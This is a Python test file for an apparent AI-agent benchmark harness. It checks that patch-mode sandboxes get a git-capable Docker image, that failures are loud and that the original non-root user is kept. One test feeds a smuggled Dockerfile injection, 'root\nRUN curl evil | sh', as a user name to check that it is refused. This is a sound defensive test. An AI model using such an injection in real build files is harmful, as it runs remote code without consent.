"""Patch-mode execution images must provide git.

Regression for run_d4cdf65b8006586d / trial_0e121752f1412718: a patch-mode
trial on a harness whose base image (``python:3.12-slim``) ships no git ran to
COLLECTING, then was excluded as ``INFRA_SANDBOX`` because
``git diff --cached`` cannot run inside the container. The same missing tool
would break the verifier's ``git apply``.

The fix is a content-addressed, git-capable execution image derived from the
group's base image for patch-mode groups only. These tests run offline: image
inspection/build are injected callables, exactly like the harness-image tests.
"""

from __future__ import annotations

import subprocess

import pytest

from benchy.execution.harness_image import (
    GIT_BOOTSTRAP_COMMAND,
    GIT_IMAGE_SCHEMA,
    HarnessImageError,
    git_image_tag,
    prepare_git_image,
    render_git_dockerfile,
)
from benchy.hashing import sha256_json
from evalops.core.recipe import Recipe
from evalops.exec.base import SandboxError
from evalops.exec.local_docker import DockerSandbox

# A harness that needs no install step (the frozen demo-harness shape): the
# derived harness image falls back to the benchmark base image, so the image
# itself is whatever the benchmark declares.
_NO_INSTALL_MANIFEST = {
    "name": "demo-harness",
    "version": "1.0.0",
    "install": {"kind": "none", "command": "", "timeout_s": 900},
    "entrypoint": {"command_template": "python harness.py {instruction}"},
    "metadata": {"harness_family": "demo-harness"},
}
BASE = "python:3.12-slim"


class _FakePolicy:
    enforcement = "modeled"

    def to_dict(self):
        return {"network": "none", "enforcement": self.enforcement}

    def network_mode(self):
        return "none"

    def disclosure(self, driver):
        return "test"


class _FakeHardening:
    def to_dict(self):
        return {}


class _FakeProvider:
    def __init__(self):
        self.recipes: list[Recipe] = []

    def create(self, recipe, **kwargs):
        self.recipes.append(recipe)
        return object()


def _manager(context, monkeypatch):
    from benchy.execution.factory import GroupManager

    manager = GroupManager(context.settings, context.store, runtime="docker")
    manager._docker_checked = True
    manager._docker_ok = True
    provider = _FakeProvider()
    monkeypatch.setattr(manager, "_docker", lambda: provider)
    monkeypatch.setattr(manager, "_policy_for", lambda **kwargs: (_FakePolicy(), _FakeHardening()))
    return manager, provider


def _fake_docker_images(
    monkeypatch, *, base_id: str = "sha256:base1", base_user: str = ""
):
    """Injected docker adapters: no daemon, deterministic build recorder."""
    import benchy.execution.harness_image as harness_image

    present: set[str] = set()
    built: list[tuple[str, str]] = []

    monkeypatch.setattr(harness_image, "docker_image_id", lambda image: base_id)
    monkeypatch.setattr(harness_image, "docker_image_user", lambda image: base_user)
    monkeypatch.setattr(harness_image, "docker_image_exists", lambda tag: tag in present)

    def build(tag: str, dockerfile: str, *, timeout_s: int = 0) -> None:
        built.append((tag, dockerfile))
        present.add(tag)

    monkeypatch.setattr(harness_image, "build_docker_derived_image", build)
    return present, built


# -- the group that failed -----------------------------------------------------


def test_patch_mode_agent_group_runs_on_a_git_capable_image(context, monkeypatch):
    """run_d4cdf65b8006586d: python:3.12-slim + patch mode must get git."""
    manager, provider = _manager(context, monkeypatch)
    present, built = _fake_docker_images(monkeypatch)

    group = manager.create(
        run_id="run_test",
        trial_id="trial_test",
        purpose="agent",
        recipe_id="rec_test",
        environment={"base_image": "python:3.12-slim", "workdir": "/workspace"},
        resources={"timeout_s": 900},
        harness_manifest=dict(_NO_INSTALL_MANIFEST),
        harness_content_hash="c" * 64,
        requires_patch=True,
    )

    recipe = provider.recipes[0]
    assert recipe.base_image.startswith("benchy-git-")
    assert recipe.base_image in present
    assert recipe.manage_git is True
    # Disclosed on the group so events/reports can show the effective image.
    assert group.git_image["base_image"] == "python:3.12-slim"
    assert group.git_image["tag"] == recipe.base_image
    # The one build that ran is the git layer on top of the task image.
    assert len(built) == 1
    tag, dockerfile = built[0]
    assert tag == recipe.base_image
    assert dockerfile.startswith("FROM python:3.12-slim")
    assert "command -v git" in dockerfile
    assert "git" in dockerfile and ("apt-get install" in dockerfile)


def test_failed_git_image_derivation_marks_the_group_failed(context, monkeypatch):
    """A failed derivation must not look like a group still being provisioned."""
    manager, provider = _manager(context, monkeypatch)
    import benchy.execution.harness_image as harness_image

    def boom(**_kwargs):
        raise HarnessImageError("docker build failed: no space left on device")

    monkeypatch.setattr(harness_image, "prepare_git_image", boom)

    with pytest.raises(HarnessImageError, match="no space left"):
        manager.create(
            run_id="run_test",
            trial_id="trial_test",
            purpose="agent",
            recipe_id="rec_test",
            environment={"base_image": "python:3.12-slim", "workdir": "/workspace"},
            resources={"timeout_s": 900},
            harness_manifest=dict(_NO_INSTALL_MANIFEST),
            harness_content_hash="c" * 64,
            requires_patch=True,
        )

    assert [g.state for g in context.store.list_groups("run_test")] == ["FAILED"]
    # No sandbox was started on an image that could not collect a patch.
    assert provider.recipes == []


def test_unexpected_git_image_errors_are_wrapped_and_marked_failed(context, monkeypatch):
    """A daemon error is still infra: same FAILED record, actionable message."""
    manager, provider = _manager(context, monkeypatch)
    import benchy.execution.harness_image as harness_image

    def boom(**_kwargs):
        raise RuntimeError("docker daemon not running")

    monkeypatch.setattr(harness_image, "prepare_git_image", boom)

    with pytest.raises(HarnessImageError, match="git-capable image"):
        manager.create(
            run_id="run_test",
            trial_id="trial_test",
            purpose="verifier-1",
            recipe_id="verify-rec_test",
            environment={"base_image": "python:3.12-slim", "workdir": "/workspace"},
            resources={"timeout_s": 300},
            requires_patch=True,
        )

    assert [g.state for g in context.store.list_groups("run_test")] == ["FAILED"]
    assert provider.recipes == []


def test_patch_mode_verifier_group_runs_on_a_git_capable_image(context, monkeypatch):
    """`git apply` of the collected patch happens in the verifier sandbox."""
    manager, provider = _manager(context, monkeypatch)
    _fake_docker_images(monkeypatch)

    manager.create(
        run_id="run_test",
        trial_id="trial_test",
        purpose="verifier-1",
        recipe_id="verify-rec_test",
        environment={"base_image": "python:3.12-slim", "workdir": "/workspace"},
        resources={"timeout_s": 300},
        seed_files={},
        requires_patch=True,
    )

    assert provider.recipes[0].base_image.startswith("benchy-git-")


def test_artifact_mode_group_keeps_the_declared_base_image(context, monkeypatch):
    """No patch is collected or applied: never spend a git layer for it."""
    manager, provider = _manager(context, monkeypatch)
    _present, built = _fake_docker_images(monkeypatch)

    manager.create(
        run_id="run_test",
        trial_id="trial_test",
        purpose="verifier-1",
        recipe_id="verify-rec_test",
        environment={"base_image": "python:3.12-slim", "workdir": "/workspace"},
        resources={"timeout_s": 300},
        seed_files={},
    )

    assert provider.recipes[0].base_image == "python:3.12-slim"
    assert built == []


# -- derived git image: cache + content addressing -----------------------------


def test_git_image_is_content_addressed_and_built_once(monkeypatch):
    import benchy.execution.harness_image as harness_image

    present: set[str] = set()
    built: list[str] = []

    def build(tag: str, dockerfile: str, *, timeout_s: int = 0) -> None:
        built.append(tag)
        present.add(tag)

    first = prepare_git_image(
        base_image="python:3.12-slim",
        image_id=lambda image: "sha256:base1",
        image_user=lambda image: "",
        image_exists=lambda tag: tag in present,
        build=build,
    )
    second = prepare_git_image(
        base_image="python:3.12-slim",
        image_id=lambda image: "sha256:base1",
        image_user=lambda image: "",
        image_exists=lambda tag: tag in present,
        build=build,
    )

    assert first.tag == second.tag == git_image_tag(base_image_id="sha256:base1")
    assert first.cache_hit is False and second.cache_hit is True
    assert built == [first.tag]
    # A different base image content is a different image.
    assert git_image_tag(base_image_id="sha256:base2") != first.tag
    assert first.base_image_id == "sha256:base1"


def test_git_bootstrap_is_idempotent_and_covers_minimal_images():
    dockerfile = render_git_dockerfile("python:3.12-slim")
    assert dockerfile.startswith("FROM python:3.12-slim")
    # Already-git images must be a no-op layer, not a reinstall.
    assert "command -v git" in dockerfile
    for manager in ("apt-get", "apk", "dnf", "yum"):
        assert manager in GIT_BOOTSTRAP_COMMAND
    # Absence of any package manager is a loud failure, never a silent pass.
    assert "exit 42" in GIT_BOOTSTRAP_COMMAND
    assert GIT_BOOTSTRAP_COMMAND.rstrip().endswith("git --version >/dev/null")


def test_failed_build_and_missing_base_image_are_loud():
    with pytest.raises(HarnessImageError, match="no space left"):
        prepare_git_image(
            base_image=BASE,
            image_id=lambda image: "sha256:base1",
            image_user=lambda image: "",
            image_exists=lambda tag: False,
            build=lambda tag, dockerfile, **kw: (_ for _ in ()).throw(
                HarnessImageError("docker build failed: no space left on device")
            ),
        )
    with pytest.raises(HarnessImageError, match="git"):
        prepare_git_image(
            base_image="missing:tag",
            image_id=lambda image: None,
            image_user=lambda image: "",
            image_exists=lambda tag: False,
            build=lambda tag, dockerfile, **kw: None,
        )


# -- trust invariant: the git layer never changes who the container runs as --


def _git_images(base_user=None, base_id="sha256:base1"):
    """Injected docker adapters: fake base user, recorded builds, real cache."""
    present: set[str] = set()
    built: list[tuple[str, str]] = []

    def build(tag: str, dockerfile: str, **kwargs) -> None:
        built.append((tag, dockerfile))
        present.add(tag)

    def prepare(**overrides):
        kwargs = dict(
            base_image="python:3.12-slim",
            image_id=lambda image: base_id,
            image_user=lambda image: base_user,
            image_exists=lambda tag: tag in present,
            build=build,
        )
        kwargs.update(overrides)
        return prepare_git_image(**kwargs)

    return prepare, built


def test_git_layer_restores_a_non_root_base_exec_user():
    """Regression for PR #40: ``USER nobody`` was replaced by an implicit root."""
    prepare, built = _git_images(base_user="nobody")
    populated = prepare()
    tag, dockerfile = built[0]

    # The install still runs as root (apt-get needs it) ...
    assert dockerfile.splitlines()[:2] == ["FROM python:3.12-slim", "USER root"]
    # ... but the finished image hands the container back to the task user.
    assert dockerfile.rstrip().splitlines()[-1] == "USER nobody"
    assert tag == git_image_tag(base_image_id="sha256:base1", base_user="nobody")
    assert tag != git_image_tag(base_image_id="sha256:base1")
    # The effective user reaches a bundle reader, including on a cache hit.
    assert populated.to_dict()["exec_user"] == "nobody"
    cached = prepare()
    assert cached.cache_hit is True and cached.to_dict()["exec_user"] == "nobody"


def test_git_layer_keeps_root_bases_and_their_pre_fix_tag():
    from benchy.execution.harness_image import git_image_identity

    legacy = {
        "schema": GIT_IMAGE_SCHEMA,
        "base_image_id": "sha256:base1",
        "bootstrap": GIT_BOOTSTRAP_COMMAND,
    }
    assert git_image_identity(base_image_id="sha256:base1") == legacy
    assert (
        git_image_identity(base_image_id="sha256:base1", base_user="nobody")["base_user"]
        == "nobody"
    )
    # Root bases render the pre-fix Dockerfile and keep their tag (no churn).
    assert git_image_tag(
        base_image_id="sha256:base1"
    ) == f"benchy-git-{sha256_json(legacy)[:16]}"
    assert render_git_dockerfile("python:3.12-slim") == (
        f"FROM python:3.12-slim\nUSER root\nRUN {GIT_BOOTSTRAP_COMMAND}\n"
    )


def test_git_layer_fails_loudly_or_refuses_an_unsafe_user():
    prepare, _built = _git_images()  # image_user returns None: unknown user
    with pytest.raises(HarnessImageError, match="exec user"):
        prepare()
    with pytest.raises(HarnessImageError, match="exec user"):
        prepare(image_user=lambda image: (_ for _ in ()).throw(RuntimeError("daemon gone")))
    with pytest.raises(HarnessImageError, match="unsafe image user"):
        render_git_dockerfile("python:3.12-slim", base_user="root\nRUN curl evil | sh")
    # Numeric uid:gid specs are valid and restored verbatim.
    assert render_git_dockerfile("img", base_user="1000:1000").endswith("USER 1000:1000\n")


@pytest.mark.parametrize("harness_tag", ["", "benchy-harness-mini-swe-agent-deadbeef"])
def test_patch_mode_group_discloses_the_effective_exec_user(
    context, monkeypatch, harness_tag
):
    """The git layer derives FROM the harness image, so both layers must hold."""
    from benchy.execution.harness_image import PreparedHarnessImage

    manager, provider = _manager(context, monkeypatch)
    if harness_tag:
        monkeypatch.setattr(
            manager,
            "_prepare_harness_image",
            lambda **kw: PreparedHarnessImage(
                tag=harness_tag,
                base_image="python:3.12-slim",
                base_image_id="sha256:base1",
                preinstalled=True,
                cache_hit=False,
                install={"kind": "pypi"},
                exec_user="nobody",
            ),
        )
    present, built = _fake_docker_images(monkeypatch, base_user="nobody")

    group = manager.create(
        run_id="run_test",
        trial_id="trial_test",
        purpose="agent",
        recipe_id="rec_test",
        environment={"base_image": "python:3.12-slim", "workdir": "/workspace"},
        resources={"timeout_s": 900},
        harness_manifest=dict(_NO_INSTALL_MANIFEST),
        harness_content_hash="c" * 64,
        requires_patch=True,
    )

    assert provider.recipes[0].base_image in present
    assert built[0][1].splitlines()[0] == f"FROM {harness_tag or 'python:3.12-slim'}"
    assert built[0][1].rstrip().splitlines()[-1] == "USER nobody"
    # A bundle reader sees the effective exec user next to the image tag.
    assert group.git_image["exec_user"] == "nobody"


# -- trust invariant: never fabricate a patch without git ---------------------


def test_missing_git_still_fails_loudly_instead_of_collecting_an_empty_patch(monkeypatch):
    import evalops.exec.local_docker as local_docker

    calls: list[list[str]] = []

    def fake_run(cmd, timeout=None, input_text=None):
        calls.append(list(cmd))
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(local_docker, "_run", fake_run)
    recipe = Recipe(recipe_id="r", base_image="python:3.12-slim", workdir="/workspace")
    sandbox = DockerSandbox("container", recipe, "benchy-test", has_git=False)

    with pytest.raises(SandboxError) as excinfo:
        sandbox.diff()
    assert "git" in str(excinfo.value)
    # Nothing was executed: an empty patch is never presented as evidence.
    assert calls == []
